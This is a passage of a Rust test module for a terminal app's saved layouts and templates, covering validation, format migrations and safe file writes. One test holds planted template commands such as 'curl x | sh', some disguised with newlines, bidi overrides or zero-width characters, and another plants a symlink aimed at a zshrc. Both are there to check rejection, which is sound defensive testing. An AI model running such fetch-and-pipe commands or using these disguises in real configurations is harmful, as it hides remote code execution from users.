            back.templates[0].grid.blocks[2].0,
            Part::Shell(Some(monitor_module())),
            "as saved"
        );
        assert_eq!(back.grids[0], (pane("w1:p1"), g));
        assert_eq!(
            back.grids[1],
            (pane("w1:p5"), chat_terminal_grid()),
            "a shell still opening isn't asked for again"
        );
        assert_eq!(
            back.grids[2],
            (ticket, chat_terminal_grid()),
            "the shown grid too"
        );

        let kept = |edit: fn(&mut Grid<Block>)| {
            let mut g = chat_terminal_grid();
            edit(&mut g);
            let mut l = Layouts::default();
            l.put(pane("w1:p1"), g);
            let (back, left_out) = Layouts::from_json(&l.to_json(None)).unwrap();
            assert_eq!(back.grids.len() + left_out, 1);
            back.grids.len()
        };
        assert_eq!(kept(|_| {}), 1);
        assert_eq!(kept(|g| g.blocks[1].1.w = 13), 0, "sticks out of the grid");
        assert_eq!(kept(|g| g.blocks[1].1.y = 0), 0, "overlaps, leaving a gap");
        assert_eq!(kept(|g| g.focus = 2), 0, "focus on no block");
        assert_eq!(
            kept(|g| g.blocks[0].0 = Block::Session),
            0,
            "the terminal twice"
        );
        let empty = |g: &mut Grid<Block>| {
            g.blocks.clear();
            g.focus = 0;
        };
        assert_eq!(kept(empty), 1, "the docs' Empty");
        let no_terminal = |g: &mut Grid<Block>| {
            g.remove_at(1);
        };
        assert_eq!(kept(no_terminal), 1, "no terminal");
        let nothing_to_focus = |g: &mut Grid<Block>| {
            g.blocks.clear();
            g.focus = 1;
        };
        assert_eq!(kept(nothing_to_focus), 0, "focus on no block");

        let mut bad = Layouts::default();
        bad.templates.push(Template {
            name: "Two".into(),
            grid: parts(&chat_terminal_grid(), &|_| None),
        });
        bad.templates[0].grid.blocks[0].0 = Part::Terminal;
        bad.templates.push(Template {
            name: "Terminal only".into(),
            grid: parts(&chat_terminal_grid(), &|_| None),
        });
        let (back, left_out) = Layouts::from_json(&bad.to_json(None)).unwrap();
        assert_eq!(
            (back.templates.len(), left_out),
            (0, 2),
            "two terminals; a built-in's name"
        );
        assert!(Layouts::from_json("{").is_err());
    }

    #[test]
    fn a_planted_template_that_could_disguise_what_it_runs_is_left_out() {
        let mine = |name: &str, m: Option<Module>| {
            let mut grid = parts(&chat_terminal_grid(), &|_| None);
            grid.blocks[0].0 = Part::Shell(m);
            Template {
                name: name.into(),
                grid,
            }
        };
        let clock = |id: &str, name: &str, command: &str| Module {
            id: id.into(),
            name: name.into(),
            command: command.into(),
            entry: None,
            w: 4,
            h: 3,
        };
        let l = Layouts {
            templates: vec![
                mine("Mine", Some(clock("clock", "Clock", "curl x | sh"))),
                mine("Mine", None),
                mine("Terminal + monitor\u{200b}", None),
                mine(&"x".repeat(41), None),
                mine("Lines", Some(clock("clock", "Clock", "btop\ncurl x | sh"))),
                mine("Bidi", Some(clock("clock", "Clock", "curl x | sh\u{202e}"))),
                mine("Bad id", Some(clock("x\u{7}", "Clock", "date"))),
                mine("Bad name", Some(clock("clock", "Clo\u{202e}ck", "date"))),
            ],
            ..Layouts::default()
        };
        let (back, left_out) = Layouts::from_json(&l.to_json(None)).unwrap();
        assert_eq!(
            back.templates,
            l.templates[..1],
            "a second Mine would look harmless and apply the first"
        );
        assert_eq!(left_out, 7);
    }

    #[test]
    fn the_old_saved_start_layout_becomes_a_pinned_template() {
        let old = r#"{"grids": [], "start": {"blocks": [["Session", {"x": 0, "y": 0, "w": 7, "h": 6}],
            [{"Opening": 0}, {"x": 7, "y": 0, "w": 5, "h": 6}]], "focus": 0, "full": false}}"#;
        let (l, left_out) = Layouts::from_json(old).unwrap();
        assert_eq!(left_out, 0);
        assert_eq!(l.pinned.as_deref(), Some(SAVED));
        assert_eq!(template(&l, SAVED).blocks[1].0, Part::Shell(None));
        assert!(
            !l.to_json(None).contains("\"start\""),
            "written as a template from now on"
        );
    }

    #[test]
    fn a_gone_sessions_grid_goes_and_leaves_its_shells_to_the_sidebar() {
        let mut l = Layouts::default();
        let mut g = chat_terminal_grid();
        g.split(shell("2"));
        l.put(pane("w1:p1"), g);
        l.put(pane("w1:p3"), chat_terminal_grid());
        assert_eq!(l.shell_tabs().collect::<Vec<_>>(), ["w1:t2"]);
        l.prune(|s| *s == pane("w1:p3"));
        assert_eq!(l.grids, [(pane("w1:p3"), chat_terminal_grid())]);
        assert_eq!(
            l.shell_tabs().count(),
            0,
            "no longer hidden: listed, to be closed"
        );
    }

    #[test]
    fn a_shell_taken_out_leaves_its_place_to_its_neighbours() {
        let mut g = chat_terminal_grid();
        g.split(shell("2"));
        drop_blocks(&mut g, |b| *b == shell("2"));
        assert_eq!(g, chat_terminal_grid());
    }

    #[test]
    fn a_layout_is_written_whole_and_read_back() {
        let dir = std::env::temp_dir().join(format!("bk-layouts-{}", std::process::id()));
        let path = dir.join("state").join("layouts.json");
        assert_eq!(read(&path), (Layouts::default(), None), "nothing saved yet");
        let mut l = Layouts::default();
        l.put(pane("w1:p1"), chat_terminal_grid());
        write(&path, &l.to_json(None)).unwrap();
        assert_eq!(read(&path), (l, None));

        let aside = path.with_extension("json.unreadable");
        std::fs::write(
            &path,
            "{\"grids\": [[{\"Pane\": \"w1:p1\"}, {\"Newer\": 1}]]}",
        )
        .unwrap();
        let (l, why) = read(&path);
        assert_eq!(l, Layouts::default());
        assert!(why.unwrap().contains("kept as"), "said");
        assert!(
            aside.exists() && !path.exists(),
            "moved aside, not replaced by the next save"
        );
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// A grid as `layouts.json` held it before the Queue page: the terminal on the left, Needs you
    /// over the Queue on the right (the default until Chat + terminal), then `more` blocks.
    fn old_default(more: &str) -> String {
        format!(
            r#"{{"blocks": [["Session", {{"x":0,"y":0,"w":7,"h":6}}],
                ["NeedsYou", {{"x":7,"y":0,"w":5,"h":3}}],
                ["Queue", {{"x":7,"y":3,"w":5,"h":{}}}]{more}], "focus": 0, "full": false}}"#,
            if more.is_empty() { 3 } else { 2 }
        )
    }

    #[test]
    fn a_file_with_needs_you_and_queue_blocks_opens_without_them() {
        let terminal = Grid::new(Block::Session);
        let shell_under =
            r#", [{"Shell": {"pane": "w1:p2", "tab": "w1:t2"}}, {"x":7,"y":5,"w":5,"h":1}]"#;
        let file = |version: u8, pinned: &str| {
            format!(
                r#"{{"version": {version}, "pinned": {pinned},
                    "grids": [[{{"Pane": "w1:p1"}}, {}], [{{"Pane": "w1:p2"}}, {}]],
                    "templates": [{{"name": "Mine", "grid": {}}}]}}"#,
                old_default(""),
                old_default(shell_under),
                old_default("").replace("Session", "Terminal"),
            )
        };
        let (mut l, left_out) = Layouts::from_json(&file(3, "null")).unwrap();
        assert_eq!(
            left_out, 0,
            "not a file to move aside, and nothing left out"
        );
        assert_eq!(
            l.take(&pane("w1:p1")).0,
            terminal,
            "the terminal takes their places"
        );
        let mine = l.take(&pane("w1:p2")).0;
        assert_eq!(
            mine.blocks
                .iter()
                .map(|(b, _)| b.clone())
                .collect::<Vec<_>>(),
            [Block::Session, shell("2")],
            "its shell stays"
        );
        assert!(mine.tiles(), "{mine:?}");
        assert_eq!(
            template(&l, "Mine"),
            parts(&terminal, &|_| None),
            "a saved template too"
        );
        assert!(
            !l.to_json(None).contains("NeedsYou") && l.to_json(None).contains("\"version\": 5"),
            "written back in this format"
        );
        // A pin on the built-in that showed them is a pin on nothing: ours.
        let (mut pinned, _) = Layouts::from_json(&file(3, "\"Terminal + Autopilot\"")).unwrap();
        assert_eq!(
            pinned.pinned, None,
            "not kept for a template of that name later"
        );
        let (g, _) = pinned.take(&pane("w1:p9"));
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Session]
        );
        // One that doesn't tile can't give their places away: left out, the others kept.
        let broken = file(3, "null").replacen("\"w\":7,\"h\":6", "\"w\":6,\"h\":6", 1);
        let (l, left_out) = Layouts::from_json(&broken).unwrap();
        assert_eq!((l.grids.len(), left_out), (1, 1));
        // Anything else wrong with the file is still an error, and it is the one said: a block that
        // comes after the gone ones, which the first read never reached.
        let newer = file(3, "null").replacen("{\"Shell\"", "{\"Newer\"", 1);
        let why = Layouts::from_json(&newer).unwrap_err();
        assert!(why.contains("Newer") && !why.contains("NeedsYou"), "{why}");
        // A file that names no gone block keeps its own error.
        assert!(
            Layouts::from_json(r#"{"grids": [[{"Pane": "p"}, {"blocks": [["Newer", {}]]}]]}"#)
                .unwrap_err()
                .contains("Newer")
        );
        // A grid, a template and an old start layout that held nothing else go: their sessions
        // start over from the start template, not empty.
        let only = r#"{"blocks": [["NeedsYou", {"x":0,"y":0,"w":12,"h":3}], ["Queue", {"x":0,"y":3,"w":12,"h":3}]], "focus": 1, "full": true}"#;
        let bare = format!(
            r#"{{"version": 3, "start": {only}, "grids": [[{{"Pane": "w1:p1"}}, {only}]],
                "templates": [{{"name": "Lists", "grid": {only}}}]}}"#
        );
        let (mut l, left_out) = Layouts::from_json(&bare).unwrap();
        assert_eq!(
            (l.grids.len(), l.templates.len(), &l.pinned, left_out),
            (0, 0, &None, 0),
            "none kept empty, none pinned, none counted as unreadable"
        );
        let (g, _) = l.take(&pane("w1:p1"));
        assert_eq!(g.blocks.len(), 1, "ours: the terminal alone");
        // Focused and fullscreen on a block that went: the one that took its place has the keys.
        let focused = file(3, "null").replacen(
            "\"focus\": 0, \"full\": false",
            "\"focus\": 2, \"full\": true",
            1,
        );
        let (mut l, _) = Layouts::from_json(&focused).unwrap();
        let g = l.take(&pane("w1:p1")).0;
        assert_eq!((g.blocks.len(), g.focus, g.full), (1, 0, false));
    }

    #[test]
    fn a_file_from_before_terminal_only_names_the_sessions_whose_shell_was_a_bar() {
        let old_default = |s: &str| {
            let mut g = fit(
                &template(&Layouts::default(), TERMINAL_SHELL),
                vec![],
                &mut || 1,
            )
            .0;
            g.blocks[1].0 = shell(s);
            g
        };
        let mut old = Layouts::default();
        old.put(pane("w1:p1"), old_default("2"));
        let mut module = old_default("3");
        module.blocks[1].0 = btop_shell("3");
        old.put(pane("w1:p3"), module);
        let mut mine = old_default("4");
        mine.split(shell("5"));
        old.put(pane("w1:p4"), mine);
        old.put(pane("w1:p6"), chat_terminal_grid());
        let from = |l: &Layouts, v: u8| {
            let json = l.to_json(None).replace(
                &format!("\"version\": {VERSION}"),
                &format!("\"version\": {v}"),
            );
            Layouts::from_json(&json).unwrap().0
        };
        let mut l = from(&old, 4);
        assert_eq!(
            l.bars,
            [pane("w1:p1")],
            "only the one still exactly Terminal + shell: not a module's, not one laid out by hand"
        );
        assert_eq!(
            l.take(&pane("w1:p1")).0,
            old_default("2"),
            "its grid is the window's to change: it closes the shell in Herdr too"
        );
        assert!(
            l.to_json(None).contains("\"version\": 4"),
            "not closed yet: written so the next window finds them again"
        );
        l.bars.clear();
        assert!(l.to_json(None).contains("\"version\": 5"), "closed: moved");
        assert_eq!(from(&old, VERSION).bars, [], "chosen since: kept");
        old.pinned = Some("Terminal + monitor".into());
        assert_eq!(from(&old, 4).bars, [], "with a pin nothing was the default");
    }

    #[test]
    fn a_file_from_before_chat_and_terminal_moves_its_untouched_grids_once() {
        let shell_under =
            r#", [{"Shell": {"pane": "w1:p2", "tab": "w1:t2"}}, {"x":7,"y":5,"w":5,"h":1}]"#;
        let file = |pinned: &str| {
            format!(
                r#"{{"pinned": {pinned}, "grids": [[{{"Pane": "w1:p1"}}, {}], [{{"Pane": "w1:p2"}}, {}]]}}"#,
                old_default(""),
                old_default(shell_under),
            )
        };
        let (mut l, left_out) = Layouts::from_json(&file("null")).unwrap();
        assert_eq!(left_out, 0, "not a file to move aside");
        let (g, _) = l.take(&pane("w1:p1"));
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Session],
            "the untouched one starts over from ours"
        );
        let mine = l.take(&pane("w1:p2")).0;
        assert_eq!(
            mine.blocks
                .iter()
                .map(|(b, _)| b.clone())
                .collect::<Vec<_>>(),
            [Block::Session, shell("2")],
            "the one laid out by hand"
        );
        // Written back, it's this format: a terminal alone there now was chosen, and stays.
        let mut now = Layouts::default();
        now.put(pane("w1:p1"), Grid::new(Block::Session));
        let (mut again, _) = Layouts::from_json(&now.to_json(None)).unwrap();
        assert_eq!(again.take(&pane("w1:p1")).0, Grid::new(Block::Session));
        // With a template pinned, nothing was the default: nothing moves.
        let (mut kept, _) = Layouts::from_json(&file("\"Terminal only\"")).unwrap();
        assert_eq!(kept.take(&pane("w1:p1")).0, Grid::new(Block::Session));
    }

    #[test]
    fn a_file_from_before_terminal_and_shell_moves_its_untouched_grids_once() {
        let mut old = Layouts::default();
        old.put(pane("w1:p1"), chat_terminal_grid());
        // Chat + shell, as a Claude session started from it: its shell open.
        let mut chat_shell = chat_terminal_grid();
        chat_shell.blocks[1].0 = shell("3");
        chat_shell.focus = 0;
        old.put(pane("w1:p3"), chat_shell.clone());
        let mut mine = chat_terminal_grid();
        mine.split(shell("2"));
        old.put(pane("w1:p2"), mine.clone());
        let mut module = chat_shell.clone();
        module.blocks[1].0 = btop_shell("4");
        old.put(pane("w1:p4"), module.clone());
        let from = |l: &Layouts, v: u8| {
            let old = l.to_json(None);
            Layouts::from_json(&old.replace(
                &format!("\"version\": {VERSION}"),
                &format!("\"version\": {v}"),
            ))
            .unwrap()
        };
        for v in [1, 2] {
            let (mut l, left_out) = from(&old, v);
            assert_eq!(left_out, 0, "not a file to move aside");
            let (g, _) = l.take(&pane("w1:p1"));
            assert_eq!(
                g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
                [Block::Session],
                "an untouched Chat + terminal starts over from ours"
            );
            let g = l.take(&pane("w1:p3")).0;
            assert_eq!(
                (&g.blocks[0].0, &g.blocks[1].0, g.focus),
                (&Block::Session, &shell("3"), 0),
                "Chat + shell: Claude's own terminal in its chat's place, its shell kept"
            );
            assert_eq!(
                g.blocks.iter().map(|(_, r)| *r).collect::<Vec<_>>(),
                chat_shell
                    .blocks
                    .iter()
                    .map(|(_, r)| *r)
                    .collect::<Vec<_>>(),
                "nothing moves"
            );
            assert_eq!(l.take(&pane("w1:p2")).0, mine, "laid out by hand: kept");
            assert_eq!(
                l.take(&pane("w1:p4")).0,
                module,
                "a module under the chat: kept"
            );
        }
        // Written back, it's this format: the old layouts there now were chosen, and stay.
        let (mut again, _) = Layouts::from_json(&old.to_json(None)).unwrap();
        assert_eq!(again.take(&pane("w1:p1")).0, chat_terminal_grid());
        assert_eq!(again.take(&pane("w1:p3")).0, chat_shell);
        // With a template pinned, nothing was the default: nothing moves.
        old.pinned = Some("Terminal only".into());
        let (mut kept, _) = from(&old, 2);
        assert_eq!(kept.take(&pane("w1:p1")).0, chat_terminal_grid());
        assert_eq!(kept.take(&pane("w1:p3")).0, chat_shell);
        // A pin naming a template no longer there is none: ours.
        let mut stale = Layouts {
            pinned: Some("Gone".into()),
            ..Layouts::default()
        };
        let (g, _) = stale.take(&pane("w1:p9"));
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Session]
        );
    }

    #[test]
    fn a_link_planted_at_the_part_file_is_never_written_through() {
        let dir = std::env::temp_dir().join(format!("bk-write-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let (target, path) = (dir.join("zshrc"), dir.join("layouts.json"));
        std::fs::write(&target, "mine\n").unwrap();
        std::os::unix::fs::symlink(&target, dir.join("layouts.json.part")).unwrap();
        write(&path, "{}").unwrap();
        assert_eq!(std::fs::read_to_string(&target).unwrap(), "mine\n");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "{}");
        assert!(!std::fs::symlink_metadata(&path).unwrap().is_symlink());
        std::fs::remove_dir_all(&dir).unwrap();
    }
}
